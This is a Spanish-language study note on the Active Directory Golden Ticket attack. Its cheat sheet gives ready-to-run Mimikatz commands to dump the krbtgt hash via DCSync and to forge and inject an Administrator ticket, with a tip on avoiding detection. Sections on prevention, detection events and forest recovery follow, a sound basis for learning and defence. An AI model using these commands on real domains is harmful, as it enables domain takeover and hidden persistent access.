---
tags:
  - activedirectory
  - goldenticket
  - kerberos
  - krbtgt
  - persistence
---
## Conceptos Clave (TL;DR)

- **Golden Ticket**: forjar TGTs para cualquier usuario, actuando como un DC. Se basa en el hash de **krbtgt**, que firma todos los tickets.
- Cualquiera que tenga el hash de krbtgt puede crear TGTs válidos que todo el dominio confía.
- Permite escalar de un dominio hijo al padre (el dominio no es un límite de seguridad) y da **persistencia elevada**. Es post-compromiso (ya se tiene Domain Admin).

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| Mimikatz | `lsadump::dcsync /user:krbtgt` y `kerberos::golden` |
| PowerView | `Get-DomainSID` |

## Cheat Sheet de Comandos

```cmd
:: 1. Obtener el hash de krbtgt (vía DCSync) y el SID del dominio
mimikatz # lsadump::dcsync /domain:eagle.local /user:krbtgt
```
```powershell
. .\PowerView.ps1
Get-DomainSID
```
```cmd
:: 2. Forjar el ticket e inyectarlo (/ptt). Acotar la vida con /renewmax y /endin (si no, dura 10 años, fácil de detectar)
mimikatz # kerberos::golden /domain:eagle.local /sid:<SID> /rc4:<hash_krbtgt> /user:Administrator /id:500 /renewmax:7 /endin:8 /ptt

:: 3. Verificar y usar
klist
dir \\dc1\c$
```

## Prevención

- Bloquear que los usuarios privilegiados se autentiquen en cualquier equipo.
- Resetear la password de **krbtgt** periódicamente (script de Microsoft `New-KrbtgtKeys.ps1`, con modo audit y replicación forzada).
- **SIDHistory filtering** entre dominios del forest, para cortar la escalada de hijo a padre.

## Detección (logs)

- Correlacionar comportamiento: un usuario privilegiado que no se autentica desde su PAW (**4624**/**4625**).
- El DC no loguea la creación del Golden Ticket, pero sí los logons al acceder a otros sistemas (origen = máquina comprometida).
- TGS pedido sin un TGT previo (tedioso por el volumen).
- Con **SID filtering**, escalada cross-domain genera **Event ID 4675**.

## Nota (recuperación de un forest comprometido)

- Resetear todas las passwords, revocar los certificados y resetear krbtgt **dos veces** en cada dominio (el history de krbtgt es 2), con al menos **10 horas** entre resets (vida máxima de ticket) para no romper servicios.
